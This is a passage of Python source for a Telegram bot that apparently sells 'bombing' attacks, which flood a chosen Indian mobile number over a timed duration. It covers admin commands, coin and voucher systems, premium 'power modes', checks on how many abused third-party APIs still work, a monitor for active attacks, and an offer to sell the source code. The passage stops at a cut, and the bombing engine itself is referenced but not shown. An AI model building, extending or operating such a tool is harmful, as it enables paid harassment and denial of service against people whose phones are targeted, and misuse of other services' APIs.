    new_bal = bomber.db.get_coins(update.effective_user.id)
    await update.message.reply_text(
        f"✅ <b>Voucher Redeemed!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 Code: <code>{code}</code>\n"
        f"🪙 Added: <b>+{result['coins']} coins</b>\n"
        f"💰 New Balance: <b>{new_bal} coins</b>",
        parse_mode="HTML",
    )


async def wallet_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await show_wallet_menu(update, context)


# ==========================================
# 🛡️ ADMIN PANEL & DB SYNC
# ==========================================
def admin_panel_markup() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📊 Stats & Logs", callback_data="adm_stats"), InlineKeyboardButton("🛡 Protected Numbers", callback_data="adm_protect_menu")],
        [InlineKeyboardButton("💎 Grant / Revoke VIP", callback_data="adm_vip_menu"), InlineKeyboardButton("🔨 Ban / Unban User", callback_data="adm_ban_menu")],
        [InlineKeyboardButton("🚀 Active Attacks", callback_data="adm_active_attacks"), InlineKeyboardButton("🚫 Banned List", callback_data="adm_banned_list")],
        [InlineKeyboardButton("💎 Premium List", callback_data="adm_premium_list"), InlineKeyboardButton("⚡ Power Modes", callback_data="adm_power_menu")],
        [InlineKeyboardButton("📢 Force Channels", callback_data="adm_channels_menu"), InlineKeyboardButton("📣 Broadcast", callback_data="adm_broadcast")],
        [InlineKeyboardButton("🎟 Voucher Manager", callback_data="adm_vouchers"), InlineKeyboardButton("🪙 Give Coins", callback_data="adm_give_coins")],
        [InlineKeyboardButton("💰 Set Prices", callback_data="adm_prices"), InlineKeyboardButton("🔍 Check APIs", callback_data="adm_check_apis")],
        [InlineKeyboardButton("🛠 Maintenance", callback_data="adm_maintenance"), InlineKeyboardButton("📥 Export DB (.txt)", callback_data="adm_export_db")],
        [InlineKeyboardButton("☁️ Backup DB Now", callback_data="adm_backup_now"), InlineKeyboardButton("🗄 DB Sync Info", callback_data="adm_dbinfo")],
        [InlineKeyboardButton("⬅️ Main Menu", callback_data="menu_home")],
    ])


async def open_admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not bomber.is_admin(user_id):
        return

    stats = bomber.db.get_stats()
    sync_status = "✅ Active" if hosting.is_active() else "⚠️ Off"
    maint_status = "🛠 ON" if bomber.db.is_maintenance() else "🟢 OFF"
    active = len(bomber.active_attacks)

    text = (
        "🛠 <b>ADMIN CONTROL PANEL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: <b>{stats['total_users']}</b>  |  💎 VIP: <b>{stats['active_premium']}</b>\n"
        f"🚫 Banned: <b>{stats['banned_users']}</b>  |  🛡 Protected: <b>{stats['protected_count']}</b>\n"
        f"📢 Channels: <b>{stats['channels_count']}</b>  |  🎯 Attacks: <b>{stats['total_attacks']}</b>\n"
        f"🪙 Total Coins: <b>{stats['total_coins']}</b>  |  🎟 Vouchers: <b>{stats['voucher_count']}</b>\n"
        f"🚀 Active Attacks: <b>{active}</b>  |  🛠 Maintenance: <b>{maint_status}</b>\n"
        f"☁️ GitHub DB Sync: <b>{sync_status}</b> (Pushes: <b>{hosting._state['pushes']}</b>)\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 {ADMIN_CONTACT}"
    )
    markup = admin_panel_markup()

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def backup_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    status_msg = await update.message.reply_text("⏳ Taking SQLite snapshot and pushing to GitHub...")
    ok, details = hosting.backup_now("chore(db): manual /backup by admin", force=True)
    prefix = "✅" if ok else "❌"
    await status_msg.edit_text(f"{prefix} <b>GitHub Backup</b>\n{details}", parse_mode="HTML")


async def dbinfo_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    local_kb = round(os.path.getsize(DB_NAME) / 1024, 2) if os.path.exists(DB_NAME) else 0
    last_ok = hosting._state["last_ok"].strftime("%Y-%m-%d %H:%M:%S UTC") if hosting._state["last_ok"] else "never"
    text = (
        "🗄 <b>DATABASE & GITHUB SYNC STATUS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• <b>Sync Enabled:</b> {'✅ Yes' if hosting.is_active() else '❌ No'}\n"
        f"• <b>Repository:</b> <code>{hosting.GH_REPO or 'none'}</code> ({hosting.GH_BRANCH})\n"
        f"• <b>Remote Path:</b> <code>{hosting._resolve_gh_path()}</code>\n"
        f"• <b>Local DB:</b> <code>{DB_NAME}</code> ({local_kb} KB)\n"
        f"• <b>Pending Changes:</b> {'🟡 Yes' if hosting._dirty.is_set() else '🟢 Clean'}\n"
        f"• <b>Debounce Interval:</b> {hosting.BACKUP_INTERVAL}s\n"
        f"• <b>Total Backups:</b> {hosting._state['pushes']}\n"
        f"• <b>Last Backup:</b> {last_ok}\n"
        f"• <b>Last SHA:</b> <code>{hosting._state['sha'] or 'none'}</code>\n"
        f"• <b>Last Status:</b> {hosting._state['last_msg']}\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def protect_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/protect 9876543210 [reason]</code>", parse_mode="HTML")
        return

    phone = context.args[0].strip()
    if not phone.isdigit() or len(phone) != 10:
        await update.message.reply_text("❌ Enter a valid 10-digit Indian phone number.")
        return

    reason = " ".join(context.args[1:]).strip() or "Protected by Admin"
    bomber.db.protect_number(phone, update.effective_user.id, reason)
    await update.message.reply_text(f"🛡️ Number <code>+91 {phone}</code> is now <b>PROTECTED</b>.", parse_mode="HTML")


async def unprotect_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/unprotect 9876543210</code>", parse_mode="HTML")
        return

    phone = context.args[0].strip()
    removed = bomber.db.unprotect_number(phone, update.effective_user.id)
    if removed:
        await update.message.reply_text(f"🔓 Number <code>+91 {phone}</code> is no longer protected.", parse_mode="HTML")
    else:
        await update.message.reply_text("ℹ️ That number was not in the protected list.")


async def protected_list_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    rows = bomber.db.get_protected_numbers()
    if not rows:
        await update.message.reply_text("🛡 No numbers are currently protected.")
        return
    lines = ["🛡 <b>PROTECTED NUMBERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for r in rows[:30]:
        lines.append(f"• <code>+91 {r['phone']}</code> — {r['reason'] or 'Protected'}")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def grant_vip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text("Usage: <code>/grant &lt;user_id&gt; &lt;days&gt;</code>", parse_mode="HTML")
        return

    target_id = int(context.args[0])
    days = int(context.args[1])
    exp = bomber.db.set_premium_days(target_id, days, extend=True)
    await update.message.reply_text(
        f"💎 Granted <b>{days} days</b> of Premium to <code>{target_id}</code>.\n"
        f"Expires: <b>{exp.strftime('%Y-%m-%d %H:%M')}</b>",
        parse_mode="HTML",
    )


async def revoke_vip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/revoke &lt;user_id&gt;</code>", parse_mode="HTML")
        return

    target_id = int(context.args[0])
    bomber.db.revoke_premium(target_id)
    await update.message.reply_text(f"🗑 Revoked Premium access from <code>{target_id}</code>.", parse_mode="HTML")


async def ban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/ban &lt;user_id&gt;</code>", parse_mode="HTML")
        return

    target_id = int(context.args[0])
    if target_id == ADMIN_ID:
        await update.message.reply_text("❌ Cannot ban the primary admin.")
        return
    bomber.db.set_ban_status(target_id, True)
    await update.message.reply_text(f"🔨 Banned user <code>{target_id}</code>.", parse_mode="HTML")


async def unban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        await update.message.reply_text("Usage: <code>/unban &lt;user_id&gt;</code>", parse_mode="HTML")
        return

    target_id = int(context.args[0])
    bomber.db.set_ban_status(target_id, False)
    await update.message.reply_text(f"✅ Unbanned user <code>{target_id}</code>.", parse_mode="HTML")


async def add_channel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text(
            "Usage: <code>/addchannel &lt;@channel or -100xxxx&gt; [https://t.me/...]</code>",
            parse_mode="HTML",
        )
        return

    chat_id = context.args[0].strip()
    invite_link = context.args[1].strip() if len(context.args) > 1 else ""
    title = chat_id
    try:
        lookup = int(chat_id) if chat_id.lstrip("-").isdigit() else chat_id
        chat_obj = await context.bot.get_chat(lookup)
        title = chat_obj.title or chat_id
        if not invite_link and getattr(chat_obj, "username", None):
            invite_link = f"https://t.me/{chat_obj.username}"
    except Exception:
        pass

    bomber.db.add_force_channel(chat_id, title=title, invite_link=invite_link)
    await update.message.reply_text(f"📢 Added force-join: <b>{title}</b> (<code>{chat_id}</code>)", parse_mode="HTML")


async def remove_channel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/remchannel &lt;@channel or -100xxxx&gt;</code>", parse_mode="HTML")
        return

    chat_id = context.args[0].strip()
    removed = bomber.db.remove_force_channel(chat_id)
    if removed:
        await update.message.reply_text(f"🗑 Removed force-join <code>{chat_id}</code>.", parse_mode="HTML")
    else:
        await update.message.reply_text("ℹ️ Channel not found in force-join list.")


async def logs_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    rows = bomber.db.get_recent_logs(20)
    if not rows:
        await update.message.reply_text("📜 No activity logs yet.")
        return

    lines = ["📜 <b>RECENT ACTIVITY LOGS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for r in rows:
        ts = str(r["created_at"])[11:19] if r["created_at"] else ""
        uid = r["user_id"] or "-"
        lines.append(f"<code>[{ts}]</code> <b>{r['action']}</b> | uid:<code>{uid}</code> | {r['details'] or ''}")
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


# ==========================================
# 🎟 VOUCHER & COIN ADMIN COMMANDS
# ==========================================
async def gen_voucher_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text(
            "Usage: <code>/genvoucher &lt;coins&gt; &lt;uses&gt; [days]</code>",
            parse_mode="HTML",
        )
        return

    coins = int(context.args[0])
    uses = int(context.args[1])
    days = int(context.args[2]) if len(context.args) > 2 and context.args[2].isdigit() else None

    if coins < 1 or uses < 1:
        await update.message.reply_text("❌ Coins and uses must be positive integers.")
        return
    if days is not None and days < 1:
        await update.message.reply_text("❌ Days must be a positive integer.")
        return

    expiry = (datetime.now() + timedelta(days=days)).isoformat() if days else None
    code = bomber.db.create_voucher(coins, uses, expiry, update.effective_user.id)
    if not code:
        await update.message.reply_text("❌ Failed to generate unique voucher code. Try again.")
        return

    exp_str = f"{days} days" if days else "Never"
    await update.message.reply_text(
        f"✅ <b>Voucher Created!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎟 <b>Code:</b> <code>{code}</code>\n"
        f"🪙 <b>Coins:</b> {coins}\n"
        f"🎯 <b>Total Uses:</b> {uses}\n"
        f"📅 <b>Expires:</b> {exp_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Users redeem with: <code>/redeem {code}</code>",
        parse_mode="HTML",
    )


async def del_voucher_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/delvoucher &lt;code&gt;</code>", parse_mode="HTML")
        return
    code = context.args[0].strip().upper()
    if bomber.db.delete_voucher(code):
        await update.message.reply_text(f"🗑 Voucher <code>{code}</code> deleted.", parse_mode="HTML")
    else:
        await update.message.reply_text(f"ℹ️ Voucher <code>{code}</code> not found.", parse_mode="HTML")


async def give_coins_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit() or not context.args[1].isdigit():
        await update.message.reply_text("Usage: <code>/givecoins &lt;user_id&gt; &lt;amount&gt;</code>", parse_mode="HTML")
        return

    target_id = int(context.args[0])
    amount = int(context.args[1])
    if amount < 1:
        await update.message.reply_text("❌ Amount must be positive.")
        return

    new_bal = bomber.db.add_coins(target_id, amount, "coin_add")
    await update.message.reply_text(
        f"🪙 Gave <b>{amount} coins</b> to <code>{target_id}</code>.\nNew balance: <b>{new_bal}</b>",
        parse_mode="HTML",
    )


async def active_attacks_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    snap = bomber.get_active_attacks_snapshot()
    if not snap:
        await update.message.reply_text("✅ No active attacks running.")
        return
    lines = ["🚀 <b>ACTIVE ATTACKS</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for a in snap:
        lines.append(
            f"• uid:<code>{a['user_id']}</code> @{a['username'] or '—'} → +91 <code>{a['phone']}</code>\n"
            f"  ├ Started: {a['started_at']}\n"
            f"  ├ Elapsed: {a['elapsed']}s / {a['duration']*60}s\n"
            f"  ├ Remaining: {a['remaining']}s\n"
            f"  └ ✅{a['success']} ❌{a['failed']} | ⚡{a['power']}%"
        )
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def maintenance_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/maintenance on</code> or <code>/maintenance off</code>", parse_mode="HTML")
        return
    arg = context.args[0].strip().lower()
    if arg not in ("on", "off"):
        await update.message.reply_text("❌ Use <code>on</code> or <code>off</code>.", parse_mode="HTML")
        return

    enable = arg == "on"
    bomber.db.set_maintenance(enable)
    if enable:
        await update.message.reply_text("🛠 Maintenance mode <b>ENABLED</b>.", parse_mode="HTML")
    else:
        await update.message.reply_text("✅ Maintenance mode <b>DISABLED</b>. Broadcasting to users...", parse_mode="HTML")
        await broadcast_back_online(context.bot)


async def broadcast_back_online(bot):
    user_ids = bomber.db.get_all_user_ids()
    sent, failed = 0, 0
    text = (
        "✅ <b>BOT IS BACK ONLINE!</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "The bot has returned from maintenance. You can use it now.\n"
        f"📩 Admin: {ADMIN_CONTACT}"
    )
    for uid in user_ids:
        try:
            await bot.send_message(chat_id=uid, text=text, parse_mode="HTML")
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1
    logger.info("Back-online broadcast: sent=%s failed=%s", sent, failed)


async def set_price_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2:
        keys = ", ".join(PURCHASE_CATALOG.keys())
        await update.message.reply_text(
            f"Usage: <code>/setprice &lt;item&gt; &lt;price&gt;</code>\n"
            f"Items: <code>{keys}</code>\n"
            f"Example: <code>/setprice pkg_10 ₹75</code>",
            parse_mode="HTML",
        )
        return

    item = context.args[0].strip()
    price = " ".join(context.args[1:]).strip()
    if item not in PURCHASE_CATALOG:
        await update.message.reply_text(f"❌ Unknown item. Valid: {', '.join(PURCHASE_CATALOG.keys())}")
        return
    bomber.db.set_price(item, price)
    await update.message.reply_text(
        f"✅ Price updated:\n<b>{PURCHASE_CATALOG[item]['name']}</b> → <b>{price}</b>",
        parse_mode="HTML",
    )


async def set_power_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if len(context.args) < 2 or not context.args[0].isdigit():
        await update.message.reply_text(
            "Usage: <code>/setpower &lt;user_id&gt; &lt;modes&gt;</code>\n"
            "Example: <code>/setpower 123456789 100,200</code>\n"
            "Modes: 100, 200, 300 (100 is always included)",
            parse_mode="HTML",
        )
        return

    target_id = int(context.args[0])
    modes_str = context.args[1].strip()
    modes = [m.strip() for m in modes_str.split(",") if m.strip()]
    if not modes:
        await update.message.reply_text("❌ Invalid modes.")
        return
    bomber.db.set_allowed_power_modes(target_id, modes)
    final_modes = bomber.db.get_allowed_power_modes(target_id)
    await update.message.reply_text(
        f"✅ Power modes set for <code>{target_id}</code>: <b>{', '.join(final_modes)}</b>",
        parse_mode="HTML",
    )


async def check_apis_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    if not ALL_APIS:
        await update.message.reply_text("❌ No APIs configured in ALL_APIS.")
        return

    status_msg = await update.message.reply_text(f"🔍 Testing {len(ALL_APIS)} APIs... This may take a moment.")
    working, broken = await bomber.check_apis()

    txt_lines = [
        "=" * 72, "API HEALTH CHECK REPORT",
        f"Generated : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"Total     : {len(ALL_APIS)}",
        f"Working   : {len(working)}",
        f"Broken    : {len(broken)}",
        "=" * 72, "", "", "[ ✅ WORKING APIs ]",
    ]
    if not working:
        txt_lines.append("  (none)")
    for w in working:
        txt_lines.append(f"  ✓ {w['name']:40s} | status:{w['status']}")
    txt_lines.append("\n\n[ ❌ BROKEN APIs ]")
    if not broken:
        txt_lines.append("  (none)")
    for b in broken:
        txt_lines.append(f"  ✗ {b['name']:40s} | status:{b['status']} | error:{b['error']}")

    txt = "\n".join(txt_lines)
    bio = io.BytesIO(txt.encode("utf-8"))
    bio.name = f"api_check_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

    summary = (
        f"🔍 <b>API CHECK COMPLETE</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Working: <b>{len(working)}</b>\n"
        f"❌ Broken : <b>{len(broken)}</b>\n"
        f"📊 Total  : <b>{len(ALL_APIS)}</b>"
    )
    await status_msg.edit_text(summary, parse_mode="HTML")
    try:
        await context.bot.send_document(
            chat_id=update.effective_user.id, document=bio, caption="📄 Full API check report"
        )
    except Exception as e:
        await update.message.reply_text(f"⚠️ Could not send file: {e}")


async def export_db_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not bomber.is_admin(update.effective_user.id):
        return
    status = await update.message.reply_text("📥 Generating database text export...")
    txt = bomber.db.export_to_text()
    bio = io.BytesIO(txt.encode("utf-8"))
    bio.name = f"stallion_db_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    await status.edit_text("✅ Export ready. Sending file...")
    try:
        await context.bot.send_document(
            chat_id=update.effective_user.id, document=bio,
            caption="📄 Full database export (human-readable txt)",
        )
    except Exception as e:
        await update.message.reply_text(f"⚠️ Could not send file: {e}")


# ==========================================
# 🔘 CALLBACK QUERY ROUTER
# ==========================================
async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not query or not query.data:
        return

    data = query.data
    user_id = query.from_user.id
    try:
        await query.answer()
    except Exception:
        pass

    if data == "verify_join":
        joined, missing = await check_force_join(context.bot, user_id)
        if joined:
            await query.edit_message_text("✅ Verification successful! Welcome.")
            await start(update, context)
        else:
            await query.edit_message_text(
                "❌ Still missing one or more required channels. Join them and tap Verify:",
                reply_markup=build_force_join_markup(missing),
            )
        return

    if not await ensure_user_allowed(update, context):
        return

    # ===== USER MENU =====
    if data == "menu_home":
        bomber.user_states.pop(user_id, None)
        await start(update, context)
    elif data == "menu_attack":
        bomber.user_states.pop(user_id, None)
        await show_attack_menu(update, context)
    elif data == "menu_premium":
        await show_premium_menu(update, context)
    elif data == "menu_account":
        await show_account_info(update, context)
    elif data == "menu_referral":
        await show_referral_info(update, context)
    elif data == "menu_wallet":
        bomber.user_states.pop(user_id, None)
        await show_wallet_menu(update, context)

    # ===== WALLET ACTIONS =====
    elif data == "wallet_daily_gift":
        if not bomber.db.can_claim_daily_gift(user_id):
            await query.edit_message_text(
                "🎁 <b>Already Claimed Today</b>\n\n"
                "You already received your daily gift. Come back tomorrow!",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("⬅️ Back to Wallet", callback_data="menu_wallet")]
                ]),
                parse_mode="HTML",
            )
            return
        new_bal = bomber.db.claim_daily_gift(user_id, DAILY_GIFT_COINS)
        await query.edit_message_text(
            f"🎁 <b>Daily Gift Claimed!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🪙 Added: <b>+{DAILY_GIFT_COINS} coins</b>\n"
            f"💰 New Balance: <b>{new_bal} coins</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Come back tomorrow for more!",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️ Back to Wallet", callback_data="menu_wallet")]
            ]),
            parse_mode="HTML",
        )
    elif data == "wallet_redeem_voucher":
        bomber.user_states[user_id] = {"step": "awaiting_voucher_code"}
        await query.edit_message_text(
            "🎟 <b>REDEEM VOUCHER</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Send your voucher code below.\n"
            "Codes are case-insensitive.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️ Cancel", callback_data="menu_wallet")]
            ]),
            parse_mode="HTML",
        )

    # ===== PACKAGES / PURCHASES =====
    elif data.startswith("pkg_"):
        pkg_key = data.split("_", 1)[1]
        real_key = pkg_key
        if not pkg_key.startswith("pkg_") and f"pkg_{pkg_key}" in PURCHASE_CATALOG:
            real_key = f"pkg_{pkg_key}"
        elif pkg_key in PURCHASE_CATALOG:
            real_key = pkg_key

        pkg = PURCHASE_CATALOG.get(real_key)
        if pkg:
            price = bomber.db.get_price(real_key)
            await query.edit_message_text(
                f"💎 <b>{pkg['name']}</b>\n"
                f"• Duration: <b>{pkg['days']} days</b>\n"
                f"• Price: <b>{price}</b>\n\n"
                f"Send your User ID (<code>{user_id}</code>) to Admin (<code>{ADMIN_CONTACT}</code>) to activate.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_premium")]]),
                parse_mode="HTML",
            )
        else:
            await query.edit_message_text(
                "❌ Package not found.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_premium")]]),
            )
    elif data == "buy_src":
        price = bomber.db.get_price("src")
        await query.edit_message_text(
            "💻 <b>BUY THIS BOT SOURCE CODE</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"• Price: <b>{price}</b>\n"
            "• Includes full Python source\n"
            "• Full deployment support\n\n"
            f"📩 Contact Admin: <code>{ADMIN_CONTACT}</code>\n"
            f"📋 Send your User ID: <code>{user_id}</code>",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_premium")]]),
            parse_mode="HTML",
        )

    # ===== DURATION =====
    elif data.startswith("dur_"):
        choice = data.split("_", 1)[1]
        if choice == "custom":
            if not bomber.is_premium(user_id):
                await query.edit_message_text(
                    "🔒 Custom attack timer is a <b>Premium</b> feature.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("💎 View Plans", callback_data="menu_premium")]]),
                    parse_mode="HTML",
                )
                return
            bomber.user_states[user_id] = {"step": "awaiting_custom_duration"}
            await query.edit_message_text(
                f"⏱ <b>Custom Timer</b>\nEnter duration in minutes (<b>1</b> to <b>{PREMIUM_DURATION}</b>):",
                parse_mode="HTML",
            )
        else:
            try:
                duration = int(choice)
            except ValueError:
                return
            if not bomber.is_premium(user_id):
                duration = min(duration, NORMAL_DURATION)
                bomber.user_states[user_id] = {
                    "step": "awaiting_phone", "duration": duration, "power": "100",
                }
                cost = duration * COIN_COST_PER_MINUTE
                await query.edit_message_text(
                    f"🎯 <b>Send Target Number</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⏱ Duration: <b>{duration} min</b>\n"
                    f"💵 Cost: <b>{cost} coins</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"Send the <b>10-digit</b> Indian mobile number:",
                    parse_mode="HTML",
                )
            else:
                if duration > PREMIUM_DURATION:
                    duration = PREMIUM_DURATION
                bomber.user_states[user_id] = {"step": "awaiting_power", "duration": duration}
                await show_power_menu(update, context, duration)

    # ===== POWER SELECTION =====
    elif data.startswith("power_"):
        power_key = data.split("_", 1)[1]
        state = bomber.user_states.get(user_id, {})
        duration = state.get("duration", NORMAL_DURATION)

        if power_key not in POWER_MODES:
            return

        allowed = bomber.get_allowed_power_modes(user_id)
        if power_key not in allowed:
            await query.edit_message_text(
                "🔒 That power mode is not available for your account.",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("⬅️ Back to Power Selection", callback_data=f"dur_{duration}")]
                ]),
                parse_mode="HTML",
            )
            return

        cfg = POWER_MODES[power_key]
        bomber.user_states[user_id] = {
            "step": "awaiting_phone", "duration": duration, "power": power_key,
        }
        await query.edit_message_text(
            f"🎯 <b>Send Target Number</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"⏱ Duration: <b>{duration} min</b>\n"
            f"⚡ Power: <b>{cfg['label']}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the <b>10-digit</b> Indian mobile number:",
            parse_mode="HTML",
        )

    # ===== ACTIVE ATTACK STOP (from admin panel) =====
    elif data.startswith("stop_atk_"):
        target_uid = int(data.replace("stop_atk_", ""))
        if bomber.is_admin(user_id) or target_uid == user_id:
            msg = await bomber.stop_bombing(target_uid)
            await query.edit_message_text(
                msg,
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Active Attacks", callback_data="adm_active_attacks")]]),
                parse_mode="HTML",
            )
        else:
            await query.answer("Not authorized", show_alert=True)

    # ===== ADMIN CALLBACKS =====
    # ✅ FIX: route maint_on/maint_off and unban_uid_/revoke_uid_ too
    elif (
        data.startswith("adm_")
        or data.startswith("maint_")
        or data.startswith("unban_uid_")
        or data.startswith("revoke_uid_")
    ) and bomber.is_admin(user_id):
        await handle_admin_callback(query, context, data, user_id)

    elif data == "admin_panel" and bomber.is_admin(user_id):
        bomber.user_states.pop(user_id, None)
        await open_admin_panel(update, context)


async def handle_admin_callback(query, context, data: str, user_id: int):
    """Handles all admin callbacks (adm_*, maint_*, unban_uid_*, revoke_uid_*)."""
    try:
        if data == "adm_stats":
            stats = bomber.db.get_stats()
            logs = bomber.db.get_recent_logs(10)
            log_lines = [
                f"• <code>{r['action']}</code> ({r['user_id']}) {r['details'] or ''}"
                for r in logs
            ] or ["No recent logs."]
            text = (
                "📊 <b>SYSTEM STATS & RECENT LOGS</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"Total Users: <b>{stats['total_users']}</b>\n"
                f"Active Premium: <b>{stats['active_premium']}</b>\n"
                f"Banned Users: <b>{stats['banned_users']}</b>\n"
                f"Protected Numbers: <b>{stats['protected_count']}</b>\n"
                f"Total Attacks: <b>{stats['total_attacks']}</b>\n"
                f"Total Coins in System: <b>{stats['total_coins']}</b>\n"
                f"Total Vouchers: <b>{stats['voucher_count']}</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                + "\n".join(log_lines)
            )
            await query.edit_message_text(
                text,
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_backup_now":
            ok, details = hosting.backup_now("chore(db): manual backup from admin panel", force=True)
            prefix = "✅" if ok else "❌"
            await query.edit_message_text(
                f"{prefix} <b>GitHub Backup Result</b>\n{details}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_dbinfo":
            local_kb = round(os.path.getsize(DB_NAME) / 1024, 2) if os.path.exists(DB_NAME) else 0
            last_ok = hosting._state["last_ok"].strftime("%Y-%m-%d %H:%M:%S UTC") if hosting._state["last_ok"] else "never"
            text = (
                "🗄 <b>DATABASE & GITHUB SYNC INFO</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"• <b>Enabled:</b> {'✅ Yes' if hosting.is_active() else '❌ No'}\n"
                f"• <b>Repo:</b> <code>{hosting.GH_REPO or 'none'}</code> ({hosting.GH_BRANCH})\n"
                f"• <b>Remote Path:</b> <code>{hosting._resolve_gh_path()}</code>\n"
                f"• <b>Local Size:</b> {local_kb} KB\n"
                f"• <b>Dirty Flag:</b> {'🟡 Yes' if hosting._dirty.is_set() else '🟢 Clean'}\n"
                f"• <b>Total Pushes:</b> {hosting._state['pushes']}\n"
                f"• <b>Last Backup:</b> {last_ok}\n"
                f"• <b>Last SHA:</b> <code>{hosting._state['sha'] or 'none'}</code>\n"
